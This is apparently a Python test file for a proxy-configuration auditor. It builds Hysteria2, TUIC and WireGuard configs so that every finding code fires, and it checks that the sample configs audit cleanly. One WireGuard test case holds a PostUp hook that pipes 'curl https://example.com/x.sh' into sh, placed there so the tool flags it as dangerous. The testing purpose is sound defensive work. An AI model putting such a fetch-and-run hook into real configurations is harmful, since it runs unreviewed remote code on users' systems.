"""Expansion gates: Hysteria2 80+ / TUIC 60+ / WireGuard 60+ checks.

Every code in others_fields.DEFS must be reachable (trigger config
below), registered with en+zh beginner text, and the sanitized samples
in examples/samples/ must audit with zero errors.
"""
import base64
import copy
import io
import json
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

from ai_proxy_doctor import Severity, audit_config
from ai_proxy_doctor.cli import main
from ai_proxy_doctor.cores import parse_wireguard_ini
from ai_proxy_doctor.others_fields import DEFS, INVENTORIES
from ai_proxy_doctor.present import EXAMPLES, TITLES, ZH

ROOT = Path(__file__).resolve().parent.parent
SAMPLES = ROOT / "examples" / "samples"
KEY1 = base64.b64encode(bytes(range(32))).decode()
KEY2 = base64.b64encode(bytes(range(32, 64))).decode()
KEY3 = base64.b64encode(bytes(range(64, 96))).decode()
UUID1 = "11111111-2222-3333-4444-555555555555"
UUID2 = "22222222-3333-4444-5555-666666666666"


def codes(findings):
    return {f.code for f in findings}


HY2_SERVER = {
    "listen": ":443",
    "tls": {"cert": "/etc/hysteria/server.crt",
            "key": "/etc/hysteria/server.key"},
    "auth": {"type": "password", "password": "a-long-random-password-1"},
    "masquerade": {"type": "proxy",
                   "proxy": {"url": "https://example.com",
                             "rewriteHost": True}},
    "bandwidth": {"up": "100 mbps", "down": "100 mbps"},
}
HY2_CLIENT = {
    "server": "example.com:443", "auth": "a-long-random-password-1",
    "tls": {"sni": "example.com"},
    "socks5": {"listen": "127.0.0.1:1080"},
    "bandwidth": {"up": "50 mbps", "down": "100 mbps"},
}
TUIC_CLIENT = {
    "relay": {"server": "example.com:443", "uuid": UUID1,
              "password": "a-long-random-password-1",
              "udp_relay_mode": "quic", "congestion_control": "bbr",
              "alpn": ["h3"], "zero_rtt_handshake": False,
              "heartbeat": "3s"},
    "local": {"server": "127.0.0.1:1080"},
}
TUIC_SERVER = {
    "server": "[::]:443", "users": {UUID1: "a-long-random-password-1"},
    "certificate": "/etc/tuic/cert.pem", "private_key": "/etc/tuic/key.pem",
    "congestion_control": "bbr", "alpn": ["h3"],
}


def S(**over):
    cfg = copy.deepcopy(HY2_SERVER)
    cfg.update(over)
    return cfg


def C(**over):
    cfg = copy.deepcopy(HY2_CLIENT)
    cfg.update(over)
    return cfg


def TC(relay_over=None, **over):
    cfg = copy.deepcopy(TUIC_CLIENT)
    cfg["relay"].update(relay_over or {})
    cfg.update(over)
    return cfg


def TS(**over):
    cfg = copy.deepcopy(TUIC_SERVER)
    cfg.update(over)
    return cfg


def WG(iface="", peer="", extra_peer=""):
    text = (f"[Interface]\nPrivateKey = {KEY1}\n"
            f"Address = 10.0.0.2/32, fd00::2/128\nDNS = 10.0.0.1\n"
            f"MTU = 1420\n{iface}\n[Peer]\nPublicKey = {KEY2}\n"
            f"AllowedIPs = 0.0.0.0/0, ::/0\n"
            f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"
            f"{peer}\n{extra_peer}")
    return parse_wireguard_ini(text)


HY2_TRIGGERS = {
    "hysteria2/unknown-field": S(bandwith={"up": "1 mbps"}),
    "hysteria2/listen-default": {k: v for k, v in S().items()
                                 if k != "listen"},
    "hysteria2/listen-range-invalid": S(listen=":50000-20000"),
    "hysteria2/listen-range-huge": S(listen=":1000-40000"),
    "hysteria2/tls-sni-guard-unknown": S(tls={"cert": "c", "key": "k",
                                              "sniGuard": "loose"}),
    "hysteria2/tls-sni-guard-disabled": S(tls={"cert": "c", "key": "k",
                                               "sniGuard": "disable"}),
    "hysteria2/acme-domains-missing": S(tls=None, acme={"email": "a@b.com"}),
    "hysteria2/acme-domain-invalid": S(
        tls=None, acme={"domains": ["https://x.com"], "email": "a@b.com"}),
    "hysteria2/acme-email-missing": S(tls=None,
                                      acme={"domains": ["example.com"]}),
    "hysteria2/acme-ca-unknown": S(tls=None, acme={
        "domains": ["example.com"], "email": "a@b.com", "ca": "buypass"}),
    "hysteria2/acme-type-unknown": S(tls=None, acme={
        "domains": ["example.com"], "email": "a@b.com", "type": "email"}),
    "hysteria2/acme-alt-port-invalid": S(tls=None, acme={
        "domains": ["example.com"], "email": "a@b.com", "type": "http",
        "http": {"altPort": 99999}}),
    "hysteria2/acme-alt-port-forwarding": S(tls=None, acme={
        "domains": ["example.com"], "email": "a@b.com", "type": "http",
        "http": {"altPort": 8888}}),
    "hysteria2/acme-dns-name-missing": S(tls=None, acme={
        "domains": ["example.com"], "email": "a@b.com", "type": "dns"}),
    "hysteria2/auth-command-missing": S(auth={"type": "command"}),
    "hysteria2/auth-command-relative": S(auth={"type": "command",
                                               "command": "auth.sh"}),
    "hysteria2/auth-http-url-invalid": S(auth={
        "type": "http", "http": {"url": "auth.example.com"}}),
    "hysteria2/auth-http-plaintext": S(auth={
        "type": "http", "http": {"url": "http://auth.example.com/check"}}),
    "hysteria2/auth-userpass-shared-password": S(auth={
        "type": "userpass",
        "userpass": {"alice": "same-long-password",
                     "bob": "same-long-password"}}),
    "hysteria2/auth-username-colon": S(auth={
        "type": "userpass", "userpass": {"al:ice": "a-long-password-1"}}),
    "hysteria2/speedtest-enabled": S(speedTest=True),
    "hysteria2/disable-udp": S(disableUDP=True),
    "hysteria2/udp-idle-timeout-invalid": S(udpIdleTimeout="soon"),
    "hysteria2/udp-idle-timeout-absurd": S(udpIdleTimeout="2h"),
    "hysteria2/sniff-timeout-absurd": S(sniff={"enable": True,
                                               "timeout": "60s",
                                               "tcpPorts": "80,443"}),
    "hysteria2/sniff-ports-invalid": S(sniff={"enable": True,
                                              "tcpPorts": "80,https"}),
    "hysteria2/sniff-all-ports": S(sniff={"enable": True}),
    "hysteria2/resolver-addr-missing": S(resolver={"type": "https",
                                                   "https": {}}),
    "hysteria2/resolver-addr-invalid": S(resolver={
        "type": "https", "https": {"addr": "dns.example.com"}}),
    "hysteria2/resolver-timeout-absurd": S(resolver={
        "type": "https", "https": {"addr": "1.1.1.1:443",
                                   "sni": "cloudflare-dns.com",
                                   "timeout": "5m"}}),
    "hysteria2/resolver-sni-missing": S(resolver={
        "type": "https", "https": {"addr": "1.1.1.1:443"}}),
    "hysteria2/acl-legacy-syntax": S(acl={"inline": ["direct(all)"]}),
    "hysteria2/acl-empty": S(acl={}),
    "hysteria2/acl-rule-no-outbound": S(acl={"rules": [{"match": "all"}]}),
    "hysteria2/acl-rule-outbound-undefined": S(acl={"rules": [
        {"outbound": "nope", "match": "all"}]}),
    "hysteria2/acl-rule-unreachable": S(acl={"rules": [
        {"outbound": "direct"}, {"outbound": "reject", "match": "all"}]}),
    "hysteria2/acl-rule-hijack-not-ip": S(acl={"rules": [
        {"outbound": "default", "hijack": "dns.example.com"}]}),
    "hysteria2/acl-geo-interval-absurd": S(acl={
        "rules": [{"outbound": "direct"}], "geoUpdateInterval": "1m"}),
    "hysteria2/outbound-duplicate-name": S(outbounds=[
        {"name": "a", "type": "direct"}, {"name": "a", "type": "direct"}]),
    "hysteria2/outbound-type-unknown": S(outbounds=[
        {"name": "a", "type": "wireguard"}]),
    "hysteria2/outbound-socks5-addr-missing": S(outbounds=[
        {"name": "a", "type": "socks5", "socks5": {}}]),
    "hysteria2/outbound-http-url-invalid": S(outbounds=[
        {"name": "a", "type": "http", "http": {"url": "proxy:8080"}}]),
    "hysteria2/outbound-http-insecure": S(outbounds=[
        {"name": "a", "type": "http",
         "http": {"url": "https://proxy.example.com", "insecure": True}}]),
    "hysteria2/outbound-direct-bind-conflict": S(outbounds=[
        {"name": "a", "type": "direct",
         "direct": {"bindDevice": "eth0", "bindIPv4": "192.0.2.1"}}]),
    "hysteria2/outbound-direct-mode-unknown": S(outbounds=[
        {"name": "a", "type": "direct", "direct": {"mode": "ipv4"}}]),
    "hysteria2/outbounds-without-acl": S(outbounds=[
        {"name": "a", "type": "direct"}, {"name": "b", "type": "direct"}]),
    "hysteria2/masquerade-status-invalid": S(masquerade={
        "type": "string", "string": {"content": "hi", "statusCode": 999}}),
    "hysteria2/masquerade-proxy-url-invalid": S(masquerade={
        "type": "proxy", "proxy": {"url": "example.com"}}),
    "hysteria2/masquerade-no-rewrite-host": S(masquerade={
        "type": "proxy", "proxy": {"url": "https://example.com"}}),
    "hysteria2/masquerade-listen-invalid": S(masquerade={
        "type": "proxy",
        "proxy": {"url": "https://example.com", "rewriteHost": True},
        "listenHTTP": ":99999"}),
    "hysteria2/masquerade-force-https-orphan": S(masquerade={
        "type": "proxy",
        "proxy": {"url": "https://example.com", "rewriteHost": True},
        "listenHTTP": ":80", "forceHTTPS": True}),
    "hysteria2/traffic-stats-secret-weak": S(trafficStats={
        "listen": "127.0.0.1:9999", "secret": "short"}),
    "hysteria2/traffic-stats-listen-invalid": S(trafficStats={
        "listen": "127.0.0.1:99999", "secret": "a-long-random-secret"}),
    "hysteria2/quic-idle-timeout-absurd": S(quic={"maxIdleTimeout": "2h"}),
    "hysteria2/quic-max-streams-absurd": S(quic={"maxIncomingStreams": 4}),
    "hysteria2/quic-window-inconsistent": S(quic={
        "initStreamReceiveWindow": 20971520,
        "maxStreamReceiveWindow": 8388608}),
    "hysteria2/quic-window-ratio": S(quic={
        "initStreamReceiveWindow": 1048576,
        "initConnReceiveWindow": 20971520}),
    "hysteria2/congestion-bbr-profile-unknown": S(congestion={
        "type": "bbr", "bbrProfile": "wild"}),
    "hysteria2/congestion-profile-with-reno": S(congestion={
        "type": "reno", "bbrProfile": "standard"}),
    "hysteria2/bandwidth-one-direction": S(bandwidth={"up": "100 mbps"}),
    "hysteria2/client-server-invalid": C(server="example.com:99999"),
    "hysteria2/client-uri-with-separate-auth": C(
        server="hysteria2://pw@example.com:443"),
    "hysteria2/client-no-mode": {k: v for k, v in C().items()
                                 if k != "socks5"},
    "hysteria2/client-mode-listen-invalid": C(
        socks5={"listen": "127.0.0.1:99999"}),
    "hysteria2/client-mode-auth-incomplete": C(socks5={
        "listen": "127.0.0.1:1080", "username": "user"}),
    "hysteria2/client-socks5-disable-udp": C(socks5={
        "listen": "127.0.0.1:1080", "disableUDP": True}),
    "hysteria2/tls-pin-malformed": C(tls={"sni": "example.com",
                                          "pinSHA256": "XYZ"}),
    "hysteria2/tls-sni-invalid": C(tls={"sni": "not a host"}),
    "hysteria2/tls-sni-ip": C(tls={"sni": "192.0.2.1"}),
    "hysteria2/tls-client-cert-incomplete": C(tls={
        "sni": "example.com", "clientCertificate": "client.crt"}),
    "hysteria2/tls-ca-with-insecure": C(tls={
        "sni": "example.com", "ca": "ca.crt", "insecure": True,
        "pinSHA256": "AB" * 32}),
    "hysteria2/fastopen-enabled": C(fastOpen=True),
    "hysteria2/lazy-fastopen-combo": C(fastOpen=True, lazy=True),
    "hysteria2/transport-type-unknown": C(transport={"type": "tcp"}),
    "hysteria2/hop-interval-conflict": C(
        server="example.com:20000-50000",
        transport={"type": "udp", "udp": {"hopInterval": "30s",
                                          "minHopInterval": "15s",
                                          "maxHopInterval": "45s"}}),
    "hysteria2/hop-interval-absurd": C(
        server="example.com:20000-50000",
        transport={"type": "udp", "udp": {"hopInterval": "1s"}}),
    "hysteria2/hop-without-port-range": C(
        transport={"type": "udp", "udp": {"hopInterval": "30s"}}),
    "hysteria2/tun-mtu-absurd": C(tun={"mtu": 100}),
    "hysteria2/tun-address-invalid": C(tun={
        "address": {"ipv4": "not-an-ip"}}),
    "hysteria2/tun-address-prefix": C(tun={
        "address": {"ipv4": "100.100.100.101/24"}}),
    "hysteria2/tun-route-invalid": C(tun={"route": {"ipv4": ["bogus"]}}),
    "hysteria2/tun-no-server-exclude": C(tun={
        "route": {"ipv4": ["0.0.0.0/0"]}}),
    "hysteria2/forwarding-listen-exposed": C(tcpForwarding=[
        {"listen": "0.0.0.0:6600", "remote": "127.0.0.1:6600"}]),
    "hysteria2/forwarding-remote-invalid": C(tcpForwarding=[
        {"listen": "127.0.0.1:6600"}]),
    "hysteria2/forwarding-duplicate-listen": C(tcpForwarding=[
        {"listen": "127.0.0.1:6600", "remote": "127.0.0.1:6600"},
        {"listen": "127.0.0.1:6600", "remote": "127.0.0.1:6601"}]),
    "hysteria2/tproxy-listen-invalid": C(tcpTProxy={"listen": ":99999"}),
    "hysteria2/quic-keepalive-absurd": C(quic={"keepAlivePeriod": "1h"}),
    "hysteria2/quic-keepalive-vs-idle": C(quic={
        "maxIdleTimeout": "10s", "keepAlivePeriod": "10s"}),
    "hysteria2/quic-chrome-parrot-off": C(quic={
        "disableChromeParrot": True}),
    "hysteria2/realm-insecure": S(realm={"insecure": True}),
    "hysteria2/realm-ip-mode-unknown": S(realm={"ipMode": "v5"}),
    "hysteria2/realm-stun-invalid": S(realm={"stunServers": ["stun"]}),
}

TUIC_TRIGGERS = {
    "tuic/unknown-field": TC({"bogus_field": 1}),
    "tuic/log-level-unknown": TC(log_level="verbose"),
    "tuic/log-level-verbose": TC(log_level="debug"),
    "tuic/client-server-invalid": TC({"server": "example.com:99999"}),
    "tuic/server-ip-invalid": TC({"ip": "example.com"}),
    "tuic/sni-invalid": TC({"sni": "not a host"}),
    "tuic/sni-ip": TC({"sni": "192.0.2.1"}),
    "tuic/disable-sni": TC({"disable_sni": True}),
    "tuic/certificates-empty": TC({"certificates": []}),
    "tuic/alpn-invalid-type": TC({"alpn": "h3"}),
    "tuic/alpn-duplicate": TC({"alpn": ["h3", "h3"]}),
    "tuic/alpn-legacy-spdy": TC({"alpn": ["h3", "spdy/3.1"]}),
    "tuic/congestion-case": TC({"congestion_control": "BBR"}),
    "tuic/heartbeat-format-invalid": TC({"heartbeat": "often"}),
    "tuic/heartbeat-too-frequent": TC({"heartbeat": "100ms"}),
    "tuic/heartbeat-too-rare": TC({"heartbeat": "5m"}),
    "tuic/send-window-absurd": TC({"send_window": 1024}),
    "tuic/receive-window-absurd": TC({"receive_window": 2**31}),
    "tuic/window-asymmetric": TC({"send_window": 8388608,
                                  "receive_window": 16777216}),
    "tuic/gc-interval-absurd": TC({"gc_interval": "1h"}),
    "tuic/gc-lifetime-absurd": TC({"gc_lifetime": "2h"}),
    "tuic/gc-lifetime-lt-interval": TC({"gc_interval": "30s",
                                        "gc_lifetime": "15s"}),
    "tuic/packet-size-small": TC({"max_udp_relay_packet_size": 600}),
    "tuic/connection-timeout-absurd": TC({"connection_timeout": "1h"}),
    "tuic/auth-timeout-absurd": TS(auth_timeout="10m"),
    "tuic/task-negotiation-timeout-absurd": TS(
        task_negotiation_timeout="10m"),
    "tuic/max-idle-time-absurd": TS(max_idle_time="2h"),
    "tuic/idle-lt-heartbeat": TC({"max_idle_time": "3s",
                                  "heartbeat": "3s"}),
    "tuic/dual-stack-mismatch": TS(server="0.0.0.0:443", dual_stack=True),
    "tuic/udp-relay-ipv6-disabled": TS(udp_relay_ipv6=False),
    "tuic/restful-exposed": TS(restful_server="0.0.0.0:6190"),
    "tuic/restful-no-token": TS(restful_server="127.0.0.1:6190"),
    "tuic/users-duplicate-password": TS(users={
        UUID1: "same-long-password", UUID2: "same-long-password"}),
    "tuic/uuid-nil": TC({"uuid": "00000000-0000-0000-0000-000000000000"}),
    "tuic/password-equals-uuid": TC({"password": UUID1}),
    "tuic/cert-path-relative": TS(certificate="cert.pem"),
    "tuic/cert-key-same-path": TS(private_key="/etc/tuic/cert.pem"),
    "tuic/local-missing": {k: v for k, v in TC().items() if k != "local"},
    "tuic/local-server-invalid": TC(local={"server": "127.0.0.1:99999"}),
    "tuic/local-auth-incomplete": TC(local={
        "server": "127.0.0.1:1080", "username": "user"}),
    "tuic/local-auth-weak": TC(local={
        "server": "127.0.0.1:1080", "username": "user",
        "password": "short"}),
    "tuic/local-max-packet-absurd": TC(local={
        "server": "127.0.0.1:1080", "max_packet_size": 100}),
    "tuic/local-dual-stack-mismatch": TC(local={
        "server": "127.0.0.1:1080", "dual_stack": True}),
    "tuic/token-weak": TC({"token": "abc", "uuid": None,
                           "password": None}),
    "tuic/token-legacy": TC({"token": "a-long-random-token-value",
                             "uuid": None, "password": None}),
    "tuic/server-listen-loopback": TS(server="127.0.0.1:443"),
    "tuic/server-listen-missing": {k: v for k, v in TS().items()
                                   if k != "server"},
    "tuic/max-external-packet-small": TS(max_external_packet_size=1100),
}

WG_TRIGGERS = {
    "wireguard/unknown-interface-key": WG(iface="BogusKey = 1"),
    "wireguard/unknown-peer-key": WG(peer="AllowedIP = 10.0.0.0/24"),
    "wireguard/duplicate-key": WG(iface="MTU = 1400"),
    "wireguard/saveconfig-true": WG(iface="SaveConfig = true"),
    "wireguard/saveconfig-invalid": WG(iface="SaveConfig = yes"),
    "wireguard/table-off-full-tunnel": WG(iface="Table = off"),
    "wireguard/table-invalid": WG(iface="Table = ???"),
    "wireguard/table-custom": WG(iface="Table = 51820"),
    "wireguard/fwmark-invalid": WG(iface="FwMark = banana"),
    "wireguard/fwmark-with-table-off": WG(
        iface="Table = off\nFwMark = 51820\n"
              "PostUp = ip route add default dev %i\n"
              "PostDown = ip route del default dev %i"),
    "wireguard/hooks-present": WG(
        iface="PostUp = sysctl -w net.ipv4.ip_forward=1\n"
              "PostDown = sysctl -w net.ipv4.ip_forward=0"),
    "wireguard/hooks-dangerous": WG(
        iface="PostUp = curl https://example.com/x.sh | sh\n"
              "PostDown = echo done"),
    "wireguard/hooks-unpaired": WG(
        iface="PostUp = iptables -A FORWARD -i %i -j ACCEPT"),
    "wireguard/hooks-unbalanced-quotes": WG(
        iface='PostUp = echo "up %i\nPostDown = echo down'),
    "wireguard/address-no-prefix": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/address-prefix-absurd": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/4\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/address-duplicate": WG(iface="Address = 10.0.0.2/32"),
    "wireguard/address-link-local": WG(iface="Address = 169.254.1.2/32"),
    "wireguard/address-ipv6-missing": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"DNS = 10.0.0.1\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 192.0.2.1:51820\n"
        f"PersistentKeepalive = 25\n"),
    "wireguard/address-ipv4-missing": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = fd00::2/128\n"
        f"DNS = fd00::1\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 192.0.2.1:51820\n"
        f"PersistentKeepalive = 25\n"),
    "wireguard/dns-invalid-entry": WG(iface="DNS = not_a_host!"),
    "wireguard/dns-search-domain-only": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\n"
        f"Address = 10.0.0.2/32, fd00::2/128\nDNS = corp.example\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 0.0.0.0/0, ::/0\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/dns-duplicate": WG(iface="DNS = 10.0.0.1"),
    "wireguard/dns-public-plaintext": WG(iface="DNS = 8.8.8.8"),
    "wireguard/dns-loopback-full-tunnel": WG(iface="DNS = 127.0.0.1"),
    "wireguard/mtu-high-fragmentation": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\n"
        f"Address = 10.0.0.2/32, fd00::2/128\nDNS = 10.0.0.1\n"
        f"MTU = 1500\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 192.0.2.1:51820\n"
        f"PersistentKeepalive = 25\n"),
    "wireguard/mtu-ipv6-too-small": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\n"
        f"Address = 10.0.0.2/32, fd00::2/128\nDNS = 10.0.0.1\n"
        f"MTU = 1200\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 192.0.2.1:51820\n"
        f"PersistentKeepalive = 25\n"),
    "wireguard/listenport-privileged": WG(iface="ListenPort = 443"),
    "wireguard/publickey-duplicate": WG(extra_peer=(
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.9.0.2/32\n")),
    "wireguard/peer-key-equals-private": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY1}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/presharedkey-duplicate": WG(
        peer=f"PresharedKey = {KEY3}",
        extra_peer=(f"[Peer]\nPublicKey = {KEY3}\n"
                    f"PresharedKey = {KEY3}\nAllowedIPs = 10.9.0.2/32\n")),
    "wireguard/key-all-zero": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {'A' * 43}=\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/key-noncanonical": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1[:-2]}B=\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/allowedips-host-bits": WG(
        peer="AllowedIPs = 10.7.0.1/24"),
    "wireguard/allowedips-duplicate": WG(
        peer="AllowedIPs = 10.7.0.0/24, 10.7.0.0/24"),
    "wireguard/allowedips-multicast": WG(
        peer="AllowedIPs = 224.0.0.0/4"),
    "wireguard/allowedips-loopback": WG(peer="AllowedIPs = 127.0.0.0/8"),
    "wireguard/endpoint-hostname-bootstrap": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\n"
        f"Address = 10.0.0.2/32, fd00::2/128\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 0.0.0.0/0, ::/0\n"
        f"Endpoint = server.example.com:51820\nPersistentKeepalive = 25\n"),
    "wireguard/endpoint-private-ip": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.168.1.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/endpoint-loopback": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 127.0.0.1:51820\nPersistentKeepalive = 25\n"),
    "wireguard/keepalive-missing-nat": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"DNS = 10.0.0.1\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 0.0.0.0/0\nEndpoint = 192.0.2.1:51820\n"),
    "wireguard/keepalive-on-server": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.1/24\n"
        f"ListenPort = 51820\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 10.0.0.2/32\nPersistentKeepalive = 25\n"),
    "wireguard/keepalive-long": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"[Peer]\nPublicKey = {KEY2}\nAllowedIPs = 10.0.0.0/24\n"
        f"Endpoint = 192.0.2.1:51820\nPersistentKeepalive = 600\n"),
    "wireguard/table-off-no-hooks": parse_wireguard_ini(
        f"[Interface]\nPrivateKey = {KEY1}\nAddress = 10.0.0.2/32\n"
        f"Table = off\n[Peer]\nPublicKey = {KEY2}\n"
        f"AllowedIPs = 10.0.0.0/24\nEndpoint = 192.0.2.1:51820\n"
        f"PersistentKeepalive = 25\n"),
}

ALL_TRIGGERS = {}
ALL_TRIGGERS.update({k: (v, "hysteria2") for k, v in HY2_TRIGGERS.items()})
ALL_TRIGGERS.update({k: (v, "tuic") for k, v in TUIC_TRIGGERS.items()})
ALL_TRIGGERS.update({k: (v, "wireguard") for k, v in WG_TRIGGERS.items()})


class CountsTest(unittest.TestCase):
    def test_check_counts_meet_targets(self):
        for core, target in (("hysteria2", 80), ("tuic", 60),
                             ("wireguard", 60)):
            n = sum(1 for c in TITLES if c.startswith(core + "/"))
            self.assertGreaterEqual(n, target, f"{core}: {n} < {target}")

    def test_inventory_doc_counts_match(self):
        doc = (ROOT / "docs" / "field-inventory-others.md").read_text(encoding="utf-8")
        for core in INVENTORIES:
            self.assertIn(f"| {core} | {len(INVENTORIES[core])} |", doc)


class EveryNewCodeReachableTest(unittest.TestCase):
    def test_defs_have_triggers_and_text(self):
        self.assertEqual(set(DEFS), set(ALL_TRIGGERS))
        for code in DEFS:
            self.assertIn(code, TITLES, code)
            self.assertIn(code, ZH, code)
            self.assertTrue(EXAMPLES.get(code), code)
            title, problem, fix = ZH[code]
            self.assertTrue(title and problem and fix, code)

    def test_each_trigger_fires(self):
        for code, (cfg, core) in sorted(ALL_TRIGGERS.items()):
            with self.subTest(code=code):
                self.assertIn(code, codes(audit_config(cfg, core)))


class SamplesGateTest(unittest.TestCase):
    def test_samples_zero_errors(self):
        expected = {
            "hysteria2-server-acme.yaml": "hysteria2",
            "hysteria2-client-socks5.yaml": "hysteria2",
            "tuic-server.json": "tuic",
            "tuic-client.json": "tuic",
            "wireguard-server.conf": "wireguard",
            "wireguard-client-split.conf": "wireguard",
        }
        for name, core in expected.items():
            with self.subTest(sample=name):
                out, err = io.StringIO(), io.StringIO()
                with redirect_stdout(out), redirect_stderr(err):
                    rc = main(["--format", "agent", "--lang", "en",
                               str(SAMPLES / name)])
                data = json.loads(out.getvalue())
                self.assertEqual(rc, 0, name)
                self.assertEqual(data["core"], core, name)
                self.assertEqual(data["summary"]["errors"], 0, name)

    def test_samples_attribution_readme(self):
        readme = (SAMPLES / "README.md").read_text(encoding="utf-8")
        for name in ("hysteria2-server-acme.yaml", "tuic-server.json",
                     "wireguard-server.conf"):
            self.assertIn(name, readme)


class CleanBasesTest(unittest.TestCase):
    def test_bases_stay_clean(self):
        self.assertEqual([f.code for f in audit_config(HY2_SERVER, "hysteria2") if f.severity.value != "info"], [])
        self.assertEqual([f.code for f in audit_config(HY2_CLIENT, "hysteria2") if f.severity.value != "info"], [])
        self.assertEqual([f.code for f in audit_config(TUIC_CLIENT, "tuic") if f.severity.value != "info"], [])
        self.assertEqual([f.code for f in audit_config(TUIC_SERVER, "tuic") if f.severity.value != "info"], [])
        self.assertEqual([f.code for f in audit_config(WG(), "wireguard") if f.severity.value != "info"], [])


if __name__ == "__main__":
    unittest.main()
